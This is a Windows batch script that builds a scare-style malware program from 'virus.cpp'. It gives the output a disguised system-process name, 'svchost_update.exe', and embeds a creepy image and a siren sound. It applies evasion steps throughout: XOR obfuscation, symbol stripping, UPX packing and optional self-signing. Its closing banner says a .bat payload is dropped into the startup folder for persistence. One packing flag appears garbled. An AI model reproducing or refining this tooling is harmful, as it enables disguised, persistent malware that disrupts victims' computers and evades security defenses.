@echo off
REM ============================================
REM  SVCHOST_UPDATE - Build Script (MinGW-w64)
REM  Clean .exe + generated .bat payload; evasion-hardened
REM ============================================

cd /d "%~dp0.."

REM bundled MinGW
if exist mingw\mingw64\bin\g++.exe set PATH=%CD%\mingw\mingw64\bin;%PATH%

echo [1/5] Converting assets...
python scripts/convert_assets.py assets/creepy_face.jpg assets/nuclear_siren.wav > src/assets.h
if errorlevel 1 ( echo ERROR: asset conversion failed & pause & exit /b 1 )

echo [2/5] Assets check...
findstr /r /c:creepy_face_data .\src\assets.h >nul || ( echo ERROR: creepy_face_data missing & pause & exit /b 1 )
findstr /r /c:nuclear_siren_data .\src\assets.h >nul || ( echo ERROR: nuclear_siren_data missing & pause & exit /b 1 )

echo [3/5] Compiling resource...
windres -i src\virus.rc -o src\virus_res.o -O coff
if errorlevel 1 ( echo ERROR: resource compilation failed & pause & exit /b 1 )

echo [4/5] Compiling virus.cpp...
g++ -O2 -s -mwindows -static -std=c++17 ^
    -Wl,--strip-all -Wl,--gc-sections -Wl,--discard-all -Wl,--as-needed ^
    -fdata-sections -ffunction-sections ^
    -Wl,--nxcompat -Wl,--dynamicbase -Wl,--high-entropy-va ^
    -DUNICODE -D_UNICODE -DXOR_KEY=0xB7 ^
    src\virus.cpp src\virus_res.o ^
    -lgdi32 -luser32 -lkernel32 -lcomctl32 -lshlwapi -lole32 -luuid ^
    -o svchost_update.exe
if errorlevel 1 ( echo COMPILATION FAILED & pause & exit /b 1 )

echo [5/5] UPX packing (if available)...
if exist upx\upx.exe goto upx1
if exist C:\upx\upx.exe goto upx2
if exist upx.exe goto upx3
echo UPX not found (skipping). https://github.com/upx/upx/releases
goto upxdone

:upx1
upx\upx.exe --best --ultra-brk svchost_update.exe
goto upxdone

:upx2
C:\upx\upx.exe --best --ultra-brk svchost_update.exe
goto upxdone

:upx3
upx.exe --best --ultra-brk svchost_update.exe
goto upxdone

:upxdone

REM optional self-sign (if a test cert + signtool exist)
if exist sign_cert.pfx (
    if exist signtool.exe signtool.exe sign /f sign_cert.pfx /p "" svchost_update.exe
)

for %%f in (svchost_update.exe) do echo Success! svchost_update.exe = %%~zf bytes

echo.
echo ============================================
echo BUILD COMPLETE: svchost_update.exe
echo core chaos in .exe + extra payload -> generated .bat in shell:startup
echo ============================================
pause
